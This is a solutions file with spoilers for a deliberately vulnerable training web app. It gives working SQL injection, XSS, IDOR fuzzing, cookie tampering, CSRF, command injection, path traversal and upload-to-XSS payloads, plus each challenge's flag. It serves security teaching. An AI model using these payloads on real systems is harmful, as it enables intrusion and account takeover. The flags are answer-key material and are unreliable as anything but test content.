# Solutions (spoilers!)

Try the in-app hints first. All of these work with the level set to **Low** and fail on **Secure**.

## 1. SQL injection — login bypass
Username: `admin'--`  Password: anything.
The query becomes `... WHERE username = 'admin'--' AND password = '...'`, so the password check is commented out.
`' OR 1=1--` also works but signs you in as the first user in the table (which here is admin).
**Flag** on the dashboard: `FLAG{sql1_l0gin_byp4ss_as_admin}`

## 2. SQL injection — UNION
In Courses search:
```
' UNION SELECT name, sql, 1 FROM sqlite_master--
' UNION SELECT name, value, 1 FROM secrets--
```
**Flag:** `FLAG{un10n_s3lect_dumps_hidden_tables}`
With sqlmap: `sqlmap -u "http://127.0.0.1:5000/courses?q=a" --dump` (add `--cookie "session=..."` for logged-in pages).

## 3. Reflected XSS
`http://127.0.0.1:5000/courses?q=<script>alert(document.domain)</script>`

## 4. Stored XSS
Post on the Freedom Wall: `<img src=x onerror="alert(document.cookie)">`
You'll see the `role=...` cookie (the Flask session cookie is HttpOnly, so JavaScript can't read it — that's a defence worth noticing).

## 5. IDOR
Logged in as `jdoe`, visit `/grades?student_id=3`, then fuzz the id. Student 1337 has the flag.
```
ffuf -u "http://127.0.0.1:5000/grades?student_id=FUZZ" -w <(seq 1 2000) -b "session=YOUR_COOKIE" -fc 404
```
**Flag:** `FLAG{idor_n0_0wnership_check}`

## 6. Broken access control
Log in as `jdoe`, change the `role` cookie from `student` to `admin` (Firefox DevTools → Storage → Cookies, or Burp), open `/admin`.
**Flag:** `FLAG{br0ken_access_c0ntrol_c00kie}`

## 7. CSRF
Save as `evil.html`, serve with `python3 -m http.server 8000`, and open `http://localhost:8000/evil.html` while logged in to the lab:
```html
<h1>You won a free scholarship!</h1>
<img src="http://127.0.0.1:5000/settings/password?new_password=hacked123" style="display:none">
```
The victim's password is now `hacked123`.

## 8. Command injection
IT Services → host: `127.0.0.1; cat cmdi_flag.txt`  (also try `; id`, `; ls -la`, `$(whoami)`)
**Flag:** `FLAG{c0mmand_injecti0n_via_ping}`

## 9. Path traversal
`/library/download?file=../secret/flag.txt`
Also: `/library/download?file=../../../../etc/passwd`
**Flag:** `FLAG{p4th_tr4versal_escaped_the_library}`

## 10. File upload
Upload `x.html` containing `<script>alert(document.domain)</script>` (or an SVG with an `onload`), then open it from "Student submissions". It runs on the lab's own origin.
Note: Python/Flask won't execute uploaded `.php` files, so this lab demonstrates upload → XSS rather than a web shell.
